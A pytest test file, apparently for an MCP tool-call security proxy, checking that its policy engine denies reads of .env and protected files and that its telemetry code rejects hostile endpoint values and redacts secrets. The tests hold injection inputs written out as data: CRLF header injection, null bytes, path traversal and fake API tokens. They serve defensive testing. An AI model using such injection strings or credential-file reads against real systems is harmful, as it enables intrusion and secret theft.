            assert fwd is not None and rej is None

            # DENY remains DENY (protected/no_access path)
            fwd, rej = await ic.handle_client_message(
                {
                    "jsonrpc": "2.0",
                    "id": 2,
                    "method": "tools/call",
                    "params": {
                        "name": "read_file",
                        "arguments": {"path": "policies/default_policy.yaml"},
                    },
                }
            )
            assert fwd is None and rej is not None
            assert rej["error"]["code"] == -32001

            # ASK_USER denied by user remains DENY (never turned into ALLOW)
            fwd, rej = await ic.handle_client_message(
                {
                    "jsonrpc": "2.0",
                    "id": 3,
                    "method": "tools/call",
                    "params": {"name": "read_file", "arguments": {"path": ".env"}},
                }
            )
            assert fwd is None and rej is not None

            # DashboardHub operations also survive broken exporter
            hub = DashboardHub(db_path, telemetry=broken_recorder)
            await hub.reset_taint_session(reset_all=True, reason="test")

    asyncio.run(scenario())
    # shutdown() never raises even when both providers raise on flush/shutdown
    broken_recorder.shutdown()


def test_cli_entrypoints_call_telemetry_shutdown_in_finally(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    db_path = tmp_path / "audit.sqlite3"
    shutdown_calls: list[str] = []

    class _FakeRecorder:
        enabled = True

        def shutdown(self) -> None:
            shutdown_calls.append("shutdown")

        def __getattr__(self, name: str):
            return lambda *args, **kwargs: None

    monkeypatch.setattr(cli, "create_telemetry_recorder", lambda cfg: _FakeRecorder())

    async def fake_stdio_proxy(*args, **kwargs) -> int:
        raise RuntimeError("boom-stdio")

    monkeypatch.setattr(cli, "run_stdio_proxy", fake_stdio_proxy)
    with pytest.raises(RuntimeError, match="boom-stdio"):
        asyncio.run(
            cli._run_wrap(
                ["echo", "hi"],
                tmp_path,
                db_path,
                None,
                telemetry_config=TelemetryConfig(enabled=True),
            )
        )
    assert len(shutdown_calls) == 1

    def fake_create_http(*args, **kwargs):
        return object()

    async def fake_serve_http(*args, **kwargs) -> None:
        raise RuntimeError("boom-http")

    monkeypatch.setattr(cli, "create_http_proxy_app", fake_create_http)
    monkeypatch.setattr(cli, "serve_http_proxy", fake_serve_http)
    with pytest.raises(RuntimeError, match="boom-http"):
        asyncio.run(
            cli._run_http_proxy(
                "https://mcp.example.test/mcp",
                "127.0.0.1",
                8766,
                tmp_path,
                db_path,
                None,
                None,
                "remote",
                None,
                telemetry_config=TelemetryConfig(enabled=True),
            )
        )
    assert len(shutdown_calls) == 2

    class _FakeDashboardServer:
        def __init__(self, *args, **kwargs) -> None:
            self.kwargs = kwargs

        async def serve(self, *, announce: bool = False, stream: object = None) -> None:
            raise RuntimeError("boom-dash")

    monkeypatch.setattr(cli, "DashboardServer", _FakeDashboardServer)
    assert cli.main(["dashboard", "--otel", "--db", str(db_path)]) == 1
    assert len(shutdown_calls) == 3


def test_telemetry_endpoint_hardening_and_redacted_display(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    for bad in (
        "http://127.0.0.1:4318%0d%0aX-Evil: 1",
        "http://127.0.0.1:4318/%00v1/traces",
        "http://127.0.0.1:4318/%5cv1%5ctraces",
        "http://127.0.0.1:4318/%2e%2e/escape",
        "http://127.0.0.1:/v1/traces",
    ):
        with pytest.raises(TelemetryConfigError):
            validate_otel_endpoint(bad)

    assert (
        derive_otlp_signal_endpoint("HTTP://127.0.0.1:4318/V1/TRACES/", "traces")
        == "http://127.0.0.1:4318/v1/traces"
    )
    assert (
        derive_otlp_signal_endpoint("HTTPS://otel.local/collector/V1/", "metrics")
        == "https://otel.local/collector/v1/metrics"
    )

    # Env vars with trailing control characters must be rejected rather than silently stripped.
    monkeypatch.setenv("OTEL_EXPORTER_OTLP_ENDPOINT", "http://127.0.0.1:4318\r\n")
    with pytest.raises(TelemetryConfigError):
        TelemetryConfig(enabled=True).resolved_endpoint()
    monkeypatch.delenv("OTEL_EXPORTER_OTLP_ENDPOINT", raising=False)

    monkeypatch.setenv("OTEL_SERVICE_NAME", "intentguard\n")
    with pytest.raises(TelemetryConfigError):
        TelemetryConfig(enabled=True).resolved_service_name()
    monkeypatch.delenv("OTEL_SERVICE_NAME", raising=False)

    assert (
        redact_endpoint_for_display(
            "https://user:supersecret@otel.example.com:4318/v1/traces?api_key=leak#frag"
        )
        == "https://otel.example.com:4318/v1/traces"
    )
    assert redact_endpoint_for_display("not a valid url \x00") == "[invalid-endpoint]"


def test_telemetry_label_scrubbing_cardinality_cap_and_post_shutdown_safety() -> None:
    # Secret patterns, zero-width chars, and overly long strings are scrubbed/capped.
    assert sanitize_telemetry_label("tool_sk-proj-ABCDEFGHIJKLMNOPQRSTUVWX") == "[REDACTED]"
    assert sanitize_telemetry_label("Bearer abcdefghijklmnopqrstuvwxyz") == "[REDACTED]"
    assert sanitize_telemetry_label("ghp_123456789012345678901234567890") == "[REDACTED]"
    assert sanitize_telemetry_label("a\u200b\ufeffb" + "x" * 100) == ("ab" + "x" * 62)

    recorder, tracer_provider, meter_provider = _make_inmemory_recorder()

    # Attacker-controlled method/tool/reason_code values are sanitized and bounded.
    recorder.record_intercept(
        method="evil/../bad method!",
        tool_name="api_key=super_secret_value_123",
        server="server-0",
        reason_code="NOT VALID REASON!",
        start_time_ns=500,
        end_time_ns=100,
    )
    span = tracer_provider.spans[0]
    assert span.attributes["mcp.method"] == "custom/invalid"
    assert span.attributes["mcp.tool"] == "[REDACTED]"
    assert span.attributes["intentguard.reason_code"] == "UNSPECIFIED"
    assert span.end_time == 500

    recorder.record_intercept(method="evil/sk-proj-ABCDEFGHIJKLMNOPQRSTUVWX")
    assert tracer_provider.spans[1].attributes["mcp.method"] == "redacted"

    # Server label cardinality is bounded at 128 distinct servers; overflow collapses to "other".
    for idx in range(1, 140):
        recorder.record_intercept(method="tools/call", tool_name="t", server=f"srv-{idx}")
    server_labels = {
        labels["server"]
        for name, _, labels in meter_provider.counters
        if name == "intentguard.decisions.total"
    }
    assert "other" in server_labels
    assert len(server_labels) <= 129

    # Post-shutdown calls are silent no-ops and repeated shutdown() is safe.
    count_before = len(tracer_provider.spans)
    metrics_before = len(meter_provider.counters)
    recorder.shutdown()
    assert tracer_provider.flush_timeouts == [2000]
    recorder.shutdown()
    recorder.record_intercept(method="tools/call", tool_name="read_file")
    recorder.record_canary_block(transport="stdio", server="fs", taint_state="SECRET_TAINT")
    recorder.record_hitl_decision(decision="DENY", transport="stdio")
    recorder.record_session_reset(actor="cli", reset_all=True)
    assert len(tracer_provider.spans) == count_before
    assert len(meter_provider.counters) == metrics_before

